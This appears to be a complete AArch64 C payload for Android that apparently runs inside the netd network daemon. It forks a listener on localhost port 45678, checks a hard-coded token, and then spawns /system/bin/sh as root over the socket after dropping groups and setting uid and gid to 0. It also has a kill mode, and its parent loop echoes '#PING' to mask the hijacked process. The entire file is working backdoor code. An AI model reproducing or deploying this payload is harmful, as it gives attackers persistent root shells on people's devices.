typedef unsigned long u64; typedef long s64; typedef unsigned int u32; typedef unsigned short u16; typedef unsigned char u8;
static inline s64 sys6(s64 n, s64 a, s64 b, s64 c, s64 d, s64 e, s64 f) {
    register s64 x0 __asm__("x0") = a, x1 __asm__("x1") = b, x2 __asm__("x2") = c,
                 x3 __asm__("x3") = d, x4 __asm__("x4") = e, x5 __asm__("x5") = f, x8 __asm__("x8") = n;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5), "r"(x8) : "memory");
    return x0;
}
static s64 sc_read(s64 fd, void *b, u64 n) { return sys6(63, fd, (s64)(u64)b, n, 0, 0, 0); }
static s64 sc_write(s64 fd, const void *b, u64 n) { return sys6(64, fd, (s64)(u64)b, n, 0, 0, 0); }
static s64 sc_close(s64 fd) { return sys6(57, fd, 0, 0, 0, 0, 0); }
static __attribute__((noreturn)) void sc_exit(int c) { sys6(93, c, 0, 0, 0, 0, 0); for (;;) {} }
static s64 sc_socket(int d, int t, int p) { return sys6(198, d, t, p, 0, 0, 0); }
static s64 sc_bind(s64 fd, const void *a, u64 l) { return sys6(200, fd, (s64)(u64)a, l, 0, 0, 0); }
static s64 sc_listen(s64 fd, int b) { return sys6(201, fd, b, 0, 0, 0, 0); }
static s64 sc_accept(s64 fd) { return sys6(202, fd, 0, 0, 0, 0, 0); }
static s64 sc_clone_child(void) { return sys6(220, 17, 0, 0, 0, 0, 0); }
static s64 sc_execve(const char *p, char *const av[], char *const ev[]) { return sys6(221, (s64)(u64)p, (s64)(u64)av, (s64)(u64)ev, 0, 0, 0); }
static s64 sc_dup3(s64 o, s64 n) { return sys6(24, o, n, 0, 0, 0, 0); }
static s64 sc_wait4(void) { return sys6(260, -1, 0, 1, 0, 0, 0); }
/* drop supplementary groups (netd inherits 3005(net_admin)) + reset gid/uid */
static s64 sc_setgroups0(void) { return sys6(159, 0, 0, 0, 0, 0, 0); }
static s64 sc_setgid0(void) { return sys6(144, 0, 0, 0, 0, 0, 0); }
static s64 sc_setuid0(void) { return sys6(146, 0, 0, 0, 0, 0, 0); }
static s64 sc_setsockopt(s64 fd, s64 level, s64 opt, const void *val, u64 len) { return sys6(208, fd, level, opt, (s64)(u64)val, len, 0); }
static s64 sc_recv(s64 fd, void *b, u64 n) { return sys6(207, fd, (s64)(u64)b, n, 0, 0, 0); }
static s64 sc_getppid(void) { return sys6(173, 0, 0, 0, 0, 0, 0); }
static s64 sc_kill(s64 pid, s64 sig) { return sys6(129, pid, sig, 0, 0, 0, 0); }

static const u8 auth_token[16] __attribute__((used)) = {
    'D','W','A','U','T','H','_','V','1','_','0','0','0','0','0','0'
};

static int read_full(s64 fd, void *buf, u64 len) {
    u8 *p = (u8 *)buf;
    u64 done = 0;
    while (done < len) {
        s64 n = sc_recv(fd, p + done, len - done);
        if (n == -4) continue;
        if (n <= 0) return -1;
        done += (u64)n;
    }
    return 0;
}

static int write_full(s64 fd, const void *buf, u64 len) {
    const u8 *p = (const u8 *)buf;
    u64 done = 0;
    while (done < len) {
        s64 n = sc_write(fd, p + done, len - done);
        if (n == -4) continue;
        if (n <= 0) return -1;
        done += (u64)n;
    }
    return 0;
}

static int token_equal(const u8 *a, const u8 *b) {
    u8 diff = 0;
    for (int i = 0; i < 16; i++) diff |= a[i] ^ b[i];
    return diff == 0;
}

static void child_loop(void) {
    s64 ping_pid = sc_getppid();
    s64 s = sc_socket(2, 1, 0);
    if (s < 0) sc_exit(1);
    unsigned char sa[16];
    for (int i = 0; i < 16; i++) sa[i] = 0;
    sa[0] = 2; sa[1] = 0; sa[2] = 0xB2; sa[3] = 0x6E; sa[4] = 127; sa[5] = 0; sa[6] = 0; sa[7] = 1;
    if (sc_bind(s, sa, 16) < 0) sc_exit(1);
    if (sc_listen(s, 8) < 0) sc_exit(1);
    for (;;) {
        s64 c = sc_accept(s);
        if (c < 0) { sc_wait4(); continue; }
        s64 p = sc_clone_child();
        if (p == 0) {
            if (s > 2) sc_close(s);
            s64 tv[2]; tv[0] = 3; tv[1] = 0;
            if (sc_setsockopt(c, 1, 20, tv, sizeof(tv)) < 0) sc_exit(1);
            u8 received_token[16];
            if (read_full(c, received_token, sizeof(received_token)) < 0) sc_exit(1);
            if (!token_equal(received_token, auth_token)) sc_exit(1);
            u8 mode;
            if (read_full(c, &mode, 1) < 0) sc_exit(1);
            if (mode == 'P') {
                static const char ready[6] = "DWRDY1";
                write_full(c, ready, sizeof(ready));
                sc_exit(0);
            }
            if (mode == 'X') {
                static const char stop[7] = "DWSTOP1";
                write_full(c, stop, sizeof(stop));
                sc_kill(ping_pid, 9);
                sc_kill(sc_getppid(), 9);
                sc_exit(0);
            }
            if (mode != 'S') sc_exit(1);
            if (sc_dup3(c, 0) < 0 || sc_dup3(c, 1) < 0 || sc_dup3(c, 2) < 0) sc_exit(1);
            if (c > 2) sc_close(c);
            /* clean root credentials: no supplementary groups */
            if (sc_setgroups0() < 0 || sc_setgid0() < 0 || sc_setuid0() < 0) sc_exit(1);
            char path[16];
            { const char *t = "/system/bin/sh"; for (int i = 0; i < 16; i++) path[i] = t[i]; }
            char a0[4]; a0[0] = 's'; a0[1] = 'h'; a0[2] = 0; a0[3] = 0;
            char *argv[2]; argv[0] = a0; argv[1] = 0;
            char e0[80];
            { const char *t = "PATH=/system/bin:/vendor/bin"; int i = 0; while (t[i]) { e0[i] = t[i]; i++; } e0[i] = 0; }
            char *envp[2]; envp[0] = e0; envp[1] = 0;
            for (s64 fd = 3; fd <= 255; fd++) sc_close(fd);
            sc_execve(path, argv, envp);
            sc_exit(1);
        }
        if (p < 0) sc_exit(1);
        if (c > 2) sc_close(c);
        sc_wait4();
    }
}

static void parent_loop(void) {
    char tgt[6]; tgt[0] = '#'; tgt[1] = 'P'; tgt[2] = 'I'; tgt[3] = 'N'; tgt[4] = 'G'; tgt[5] = 10;
    int st = 0;
    char b[256];
    for (;;) {
        s64 n = sc_read(0, b, sizeof(b));
        if (n <= 0) sc_exit(0);
        for (int i = 0; i < n; i++) {
            char ch = b[i];
            if (ch == tgt[st]) {
                st++;
                if (st == 6) { sc_write(1, tgt, 6); st = 0; }
            } else {
                st = (ch == tgt[0]) ? 1 : 0;
            }
        }
    }
}

__attribute__((noreturn)) void _start(void) {
    asm volatile("bti c");
    s64 pid = sc_clone_child();
    if (pid == 0) { child_loop(); sc_exit(0); }
    if (pid < 0) sc_exit(1);
    parent_loop(); sc_exit(0);
}
